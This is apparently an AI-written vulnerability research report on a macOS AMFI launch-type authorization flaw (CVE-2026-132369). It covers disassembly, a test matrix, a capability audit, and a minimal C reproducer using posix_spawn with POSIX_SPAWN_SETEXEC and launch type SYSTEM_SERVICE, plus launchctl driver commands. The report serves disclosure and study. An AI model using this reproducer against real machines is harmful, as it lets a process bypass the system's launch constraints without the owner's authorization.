# AMFI_132369_MAC_VERIFY.md — CVE-2026-132369 launch-type parent-trust gate, verified on this Mac

> AI-generated security research (same notice as AGENTS.md). Authorized research on the
> owner's own machine, coordinated disclosure. Every claim below is backed by a command,
> a disassembly, or a captured receipt; re-verify before trusting.

**Question:** is the AMFI launch-type authorization bug (CVE-2026-132369) observable on this
Mac, and what is the minimal reproducing setup?

**Answer:** **Yes, the bug is observable.** This Mac runs the **pre-fix** AMFI logic
(`LC_SOURCE_VERSION 1171.0.3`, the string `(parent changed: %d)`, no `(parent trusted? %d)`).
The gate allows `launch_type = SYSTEM_SERVICE (1)` for a **non-launchd requester** whenever that
requester's *parent* is launchd and unchanged. The minimal reproducer is a launchd-child process
calling `posix_spawn` with **`POSIX_SPAWN_SETEXEC`** + `posix_spawnattr_set_launch_type_np(attr, 1)`;
the exec'd image runs as a system-service process (`uid=501 ppid=1`) instead of being killed.

---

## 1. Environment

| Item | Value |
|---|---|
| OS | macOS **27.0** (Golden Gate), build **26A5368g** |
| Kernel | Darwin 27.0.0, `xnu-13432.0.5.501.1~2/RELEASE_ARM64_T8103` |
| AMFI kext | `com.apple.driver.AppleMobileFileIntegrity` loaded (CFBundleVersion 1.0.5) |
| AMFI `LC_SOURCE_VERSION` | **1171.0.3** |
| AMFI `LC_UUID` | `469806A9-FC89-30B4-BBBC-DEC0CB7E7E20` |
| AMFI cstring | `AMFI: Only launchd can set the system service launch type (parent changed: %d)` — **present** |
| AMFI cstring | `...(parent trusted? %d)` — **absent** (`grep -c` = 0) |

`sw_vers` → `ProductVersion 27.0`, `BuildVersion 26A5368g`; `uname -r` → `27.0.0`.

The AMFI binary is not on disk as a loose executable; it is in the boot kernel collection:

```
KC=/System/Volumes/Preboot/<bootUUID>/boot/<hash>/System/Library/Caches/com.apple.kernelcaches/kernelcache
ipsw kernel dec "$KC" -o kc_dec
ipsw kernel extract kc_dec/kernelcache.decompressed com.apple.driver.AppleMobileFileIntegrity -o amfi_mac
```

The extracted kext keeps its symbols (`nm`), which is how the gate was identified.

---

## 2. The gate as it exists on this Mac (pre-fix)

`nm` on the extracted kext gives the relevant symbols (kext vmaddrs):

| Symbol | vmaddr |
|---|---|
| `LaunchTypeSystemServicePolicy::launchTypeIsAllowed(SystemFacts&, ProcessAccessor&, ProcessAccessor&, LaunchConstraintError_t&)` | `0xfffffe00099cd1fc` |
| `ParentProcHasChanged(ProcessAccessor&, ProcessAccessor&)` | `0xfffffe00099c7924` |
| `ProcessAccessor::isInitProc()` | `0xfffffe00099ad96c` |
| `proc_check_launch_constraints` (exec-path hook) | `0xfffffe00099b96b4` |

`LaunchTypeSystemServicePolicy::launchTypeIsAllowed` (the Mac equivalent of the iOS
`0xfffffff0092486cc` function) is:

```
bl parentProcHasChanged(a2, a3)      ; w21
bl LaunchTypePolicy::appleInternalAllowed(...) ; if true -> allow
bl ProcessAccessor::isInitProc(a3)   ; w0
orn w8, w21, w0                     ; allow = isInitProc(a3) && !parentChanged(a2,a3)
tbz w8, #0, allow
```

with the helpers resolving to:

```
isInitProc:        ldr x0,[x0,#0x80] ; bl _proc_isinitproc
parentProcHasChanged: ldr x0,[a2,#0x80] ; bl _proc_orig_ppidversion
                      ldr x0,[a3,#0x80] ; bl _proc_pidversion
                      cmp ; cset ne
```

`proc_check_launch_constraints(p, pid1, pid2, ...)` builds the three accessors as
`ProcessAccessor(p)` (the exec'ing process, **a2**), `ProcessAccessor(pid1)` (**a3**, the
exec'ing process's **parent**), `ProcessAccessor(pid2)` (**a4**, the responsible pid). So:

```
macOS 27.0:  allow = appleInternalAllowed || ( proc_isinitproc(parent) && !parentChanged(child,parent) )
```

`parentChanged` = the child's **original** parent pidversion ≠ the **current** parent's pidversion.
The requester itself is never required to be launchd — only its *parent*.

On 27.3 (iOS disassembly, see `AMFI_132369.md`) this becomes
`allow = check2 || (parent_trusted(a2,a3,a4) && check3(a3))` with
`parent_trusted = (pred1(a2)||pred2(a2)||pred3(a2)) && !pid_diff(a3,a4)`.
The predicates moved **onto the child** (`a2`) and the parent must equal the responsible process.
This Mac has none of that.

---

## 3. Tools and exact commands

All test sources/binaries live in
`<workdir>/amfi_132369/`
(no repo files were modified except this report).

```
xcrun -sdk macosx clang -fobjc-arc -framework Foundation -framework IOKit \
  <repo>/amskiy/poc_amfi_132369.m -o amfi_poc
```

The matrix used three small drivers built from the PoC's helpers: `amfi_matrix <target> <lt> [args]`
(normal `posix_spawn`), `amfi_setexec <target> <lt> [args]` (adds `POSIX_SPAWN_SETEXEC`),
`amfi_orphan <target> <lt> [args]` (fork, the parent exits, the child is reparented to launchd, then
SETEXEC). Everything is driven through `launchctl submit` so the driver's parent is launchd:

```
launchctl submit -l com.ds.B -o /dev/null -e /dev/null -- ./amfi_setexec /bin/sh 1 -c 'echo RAN uid=$(id -u) ppid=$PPID > m_B'
launchctl list com.ds.B | grep LastExitStatus     # 0 = ran, 9 = SIGKILL, 19712 = exit 77
launchctl remove com.ds.B
```

The consolidated run is `run_matrix.sh` (output in `matrix_output.txt`).

---

## 4. Observed matrix (this Mac)

`LastExitStatus` is the raw wait status: `0` = exited 0, `9` = killed by SIGKILL (AMFI
`CS_KILLED`), `19712` = exited 77. "marker" = the target's own output file, proof it executed.

| # | target | launch type | requester's parent | result |
|---|---|---|---|---|
| A | `/bin/sh` | 0 NONE | launchd | **ran** (`status=0`, marker RAN) |
| B | `/bin/sh` | **1 SYSTEM_SERVICE** | launchd | **ran** (`status=0`, marker `RAN uid=501 ppid=1`) |
| C | `/usr/sbin/cfprefsd` | **1 SYSTEM_SERVICE** | launchd | **ran** (live pid, `ps`: `uid 501 ppid 1 /usr/sbin/cfprefsd`) |
| D | `/usr/libexec/opendirectoryd` | **1 SYSTEM_SERVICE** | launchd | **ran**, exited 77 (`status=19712`) |
| E | own ad-hoc binary `amfi_marker` | 1 SYSTEM_SERVICE | launchd | killed (`status=9`) — target has no platform/LWCR signature |
| F | `/bin/sh` | 2 SYSDIAGNOSE | launchd | killed (`status=9`) |
| G | `/bin/sh` | 3 APPLICATION | launchd | ran (`status=0`, marker RAN) |
| H | `/bin/sh` (non-SETEXEC spawn) | 1 SYSTEM_SERVICE | launchd child | **killed** (`CS_KILLED`, no marker) |
| I | `/bin/sh` | 0 NONE | zsh | ran (exit 0, marker RAN) |
| J | `/bin/sh` | 1 SYSTEM_SERVICE | zsh | **killed** (SIGKILL, exit 137, no marker) |
| K | `/bin/sh` (reparented orphan, ppid=launchd) | 1 SYSTEM_SERVICE | launchd, but original parent dead | **killed** (no marker) |

CS flags observed on refused children (from the PoC `csops` receipt), e.g. `/bin/sh` lt=1:
`0x27011b11 = CS_VALID|CS_HARD|CS_RESTRICT|CS_KILLED|CS_PLATFORM_BINARY|CS_SIGNED`.
The lt=0 control child: `0x26011b11` (same, without `CS_KILLED`).

---

## 5. Interpretation

- **A/B/G** show the vulnerable allow: a process that is merely a **child of launchd** obtains
  SYSTEM_SERVICE (and APPLICATION) launch type. The requester is not launchd.
- **H** shows why `SETEXEC` matters: a normal `posix_spawn` creates a child whose parent is the
  spawner (not init), so it is denied. `POSIX_SPAWN_SETEXEC` execs *in the caller*, keeping the
  caller's launchd parent, which is exactly what the gate inspects.
- **J** shows the `isInitProc` half: a non-launchd parent is denied.
- **K** shows the `!parentChanged` half: a reparented child (current parent launchd, original
  parent dead) is denied even though its current parent is init. Both predicates are live and
  behave exactly as the disassembly predicts.
- **E/F** are the target-side constraint, not the parent gate: an ad-hoc unsigned target and the
  SYSDIAGNOSE type are rejected regardless. `/bin/sh` (platform) and real daemons pass.

This is **pre-fix behavior**: the build contains the `(parent changed: %d)` gate, and the observed
truth table matches it exactly. The 27.3 fix (per `AMFI_132369.md`) moves trust onto the child
and requires parent == responsible, which this build does not do. We cannot execute 27.3 on this
Mac (it runs 27.0), so the fixed-side denial is established by disassembly, not by a live A/B.

---

## 6. Minimal reproducing setup

1. Run any process whose parent is launchd (a LaunchAgent, or an app launched by LaunchServices).
2. From it:
   ```c
   posix_spawnattr_t attr; posix_spawnattr_init(&attr);
   posix_spawnattr_setflags(&attr, POSIX_SPAWN_SETEXEC);       // exec in place, parent stays launchd
   posix_spawnattr_set_launch_type_np(&attr, 1);               // SYSTEM_SERVICE
   posix_spawn(NULL, "/bin/sh", NULL, &attr, argv, environ);   // argv e.g. {"-c", "id"}
   ```
3. On this Mac the image runs as a system-service process (`uid=501 ppid=1`). With a non-launchd
   parent, or after reparenting, the same call is killed (`CS_KILLED`).

The simplest local driver is `./amfi_setexec /bin/sh 1 -c 'id'` submitted as a launchd job
(`launchctl submit ...`).

---

## 7. Limits

- The Mac AMFI is `1171.0.3`, a different build number from the iOS `1171.40.9`/`1171.60.2`
  analyzed in `AMFI_132369.md`, but the same vulnerable gate and the same `__Z...` structure.
- No 27.3 macOS build was available, so the fixed side is from disassembly only.
- The three 27.3 child-trust predicates are kernel imports not recoverable from the kext; which
  exact children they reject cannot be settled on this machine.
- `SETEXEC` is a public `posix_spawn` flag; no private API is needed for the reproducer.

## 8. Artifacts (session-local, not in the repo)

`amfi_poc`, `amfi_matrix(.m)`, `amfi_setexec(.m)`, `amfi_orphan(.m)`, `amfi_marker(.c)`,
`run_matrix.sh`, `matrix_output.txt`, `amfi_mac/` (extracted kext), `amfi_mac_text.asm`
(llvm-objdump), `kc_dec/`, `amfi_observe(.m)` (pid-state dumper), `state_*.log`,
`inh_*.log` (inheritance), `reexec.txt`.

---

## 9. What the process gets (follow-up audit)

> Follow-up to §1–8: with the primitive confirmed, measure precisely what the
> SYSTEM_SERVICE process obtains. All work is in
> `<workdir>/amfi_132369/`; this file is
> the only repo change.

### 9.1 Method

`amfi_observe <pid> [label]` (C/ObjC, no repo changes) dumps for an arbitrary same-uid pid:
`proc_pidpath`, `proc_pidinfo(PROC_PIDTBSDINFO)` (uid/gid/ppid/comm), `csops(CS_OPS_STATUS)`
with decoded flags, `csops(CS_OPS_TEAMID)`, `csops(CS_OPS_ENTITLEMENTS_BLOB)` decoded as a
plist, and `sandbox_check(pid, …)` via `dlsym` (`SANDBOX_FILTER_NONE` plus a file-read and a
network-outbound probe). It is run as a child of the launched `/bin/sh` but queries the shell's
pid (`$$`), so the dump is of the SYSTEM_SERVICE process itself:

```
launchctl submit -l com.ds.state.1 -o state_1.log -e /dev/null -- \
  ./amfi_setexec /bin/sh 1 -c 'id; echo pid=$$ ppid=$PPID; ps -o pid,ppid,uid,gid,flags,comm -p $$; ./amfi_observe $$ sh-lt1; sleep 2'
cat state_1.log
```

`amfi_setexec <target> <lt>` = `posix_spawn` with `POSIX_SPAWN_SETEXEC` +
`posix_spawnattr_set_launch_type_np(attr, lt)`; `launchctl submit` makes its parent launchd.

### 9.2 Marker dump: lt=0 vs lt=1 (`/bin/sh`)

| field | lt=0 (control) | lt=1 (SYSTEM_SERVICE) |
|---|---|---|
| uid / euid / gid / egid | 501 / 501 / 20 / 20 | 501 / 501 / 20 / 20 |
| groups | `staff,everyone,localaccounts,_appserverusr,admin,_appserveradm,sharepoint,…` | **identical** |
| pid / ppid | 3029 / **1** | 3042 / **1** |
| executable path | `/bin/bash` (comm `bash`) | `/bin/bash` (comm `bash`) |
| parent path | launchd (`ppid=1`) | launchd (`ppid=1`) |
| `csops(CS_OPS_STATUS)` | `0x26010b01` `CS_VALID\|CS_HARD\|CS_RESTRICT\|CS_PLATFORM_BINARY\|CS_SIGNED` | **identical** |
| `csops(CS_OPS_TEAMID)` | ENOENT (no team id) | **identical** |
| entitlements blob | `magic=0x0 len=0` (empty) | **identical** |
| `sandbox_check(NONE)` | 0 (not sandboxed) | **identical** |
| sandbox file-read `/etc/passwd` / network-outbound | 0 / 0 | **identical** |
| `ps … flags` | `4004` | **identical** |

No field differs. The launch type is not exposed through `csops`, `proc_pidinfo` or `ps`.

### 9.3 What the launch type actually authorizes (exec table)

Same launchd parent, `SETEXEC`, `LastExitStatus` (0 = ran, 9 = SIGKILL by AMFI, 19712 = exit 77):

| target binary | lt=0 | lt=1 | note |
|---|---|---|---|
| `/bin/sh` | ran | ran | |
| `/usr/bin/logger` | ran | ran | |
| `/usr/libexec/opendirectoryd` | **killed (9)** | **ran (exit 77)** | requires SYSTEM_SERVICE |
| `/usr/sbin/cfprefsd` | **killed (9)** | **ran (live pid, uid 501)** | requires SYSTEM_SERVICE |
| `/bin/launchctl` | ran | **killed (9)** | its constraints forbid SYSTEM_SERVICE |
| own ad-hoc `amfi_marker` | — | killed (9) | no platform/LWCR signature |

So the launch type is **exclusive, not additive**: it unlocks binaries that demand SYSTEM_SERVICE
and locks out binaries that demand the normal launch type.

### 9.4 What a daemon gets when launched this way (`cfprefsd`, lt=1)

Observed with `amfi_observe` on the live pid (uid 501, ppid 1):

- `csops status = 0x26015b11` (`CS_VALID|CS_HARD|CS_RESTRICT|CS_PLATFORM_BINARY|CS_SIGNED`) — same
  as the launchd-managed `cfprefsd` (pid 204).
- Entitlements blob `magic=0xfade7171 len=1073`, decoded: `platform-application`,
  `com.apple.security.hardened-process(.checked-allocations)`,
  `com.apple.private.xpc.launchd.ios-system-session`,
  `com.apple.private.security.storage.preferences`,
  `seatbelt-profiles = (cfprefsd)`, `system-groups = (systemgroup.com.apple.cfpreferences.managed)`, …
  — **the binary's own entitlements**, identical to the launchd instance.
- `sandbox_check == 1` (**SANDBOXED**): the `cfprefsd` seatbelt profile is applied from the binary's
  entitlements, not from the (unsandboxed) launching job. `file-read /etc/passwd = 0` (allowed),
  `network-outbound = 1` (denied).
- The process runs as **uid 501**, not root: the daemon's code runs with its own entitlements and
  sandbox, but with the caller's credentials.

### 9.5 Inheritance

From a SYSTEM_SERVICE `/bin/sh` (parent lt=1) and a normal `/bin/sh` (parent lt=0), each runs the
same non-SETEXEC spawns:

| grandchild action | from lt=0 parent | from lt=1 parent |
|---|---|---|
| spawn `opendirectoryd`, lt=0 | killed | killed |
| spawn `opendirectoryd`, lt=1 | killed | killed |
| spawn `/bin/sh`, lt=1 | killed | killed |
| spawn `/bin/sh`, lt=0 | ran | ran |

**Nothing is inherited.** The launch type is a per-process, exec-time authorization; a child's
gate still sees its own parent (the shell), not launchd. Re-acquisition only works while the
process's own parent is launchd (a process can `exec` into a SETEXEC driver and re-request it),
which is re-acquisition, not persistence.

### 9.6 Restricted mach services

Could not be attributed to launch type:

- `/bin/launchctl print system/com.apple.logd` succeeds as uid 501 at **lt=0** (so that port is not
  restricted), and `launchctl` is **killed at lt=1** by its own launch constraints, so it cannot be
  used as a SYSTEM_SERVICE connector.
- The binaries that do run at lt=1 (`cfprefsd`, `opendirectoryd`) are sandboxed by their own
  profiles and expose no request interface we control; `logger` runs at both launch types.
- This axis remains **SHAPE** (attempted, not isolated).

### 9.7 Concrete capability differences (measured)

1. **PROVEN** — a non-launchd requester can exec binaries that require the system-service launch
   type: `opendirectoryd` and `cfprefsd` are killed at lt=0 and run at lt=1.
2. **PROVEN** — the grant is exclusive: `launchctl` runs at lt=0 and is killed at lt=1.
3. **PROVEN** — no credential or policy change: uid/gid/groups, `csops` flags, team id,
   entitlements and sandbox are byte-identical for `/bin/sh` at lt=0 vs lt=1; a daemon launched
   this way keeps its own entitlements/sandbox but stays uid 501.
4. **PROVEN** — no inheritance: children of the SYSTEM_SERVICE process get nothing.
5. **SHAPE** — whether a SYSTEM_SERVICE process can talk to a mach service that gates on launch
   type. Not isolated here (see 9.6).

**Summary:** CVE-2026-132369 gives a uid-501 process the SYSTEM_SERVICE launch type, and with it
exactly one measured capability: **the right to execute binaries whose launch constraints demand
that type** (and the loss of the normal launch type). It does **not** change uid, entitlements,
sandbox or CS flags, is not inherited, and is not re-acquirable except by a process whose parent is
launchd. The security value therefore lies in running a binary the system treats as a system
service under the caller's uid, not in any credential the launch type itself confers.
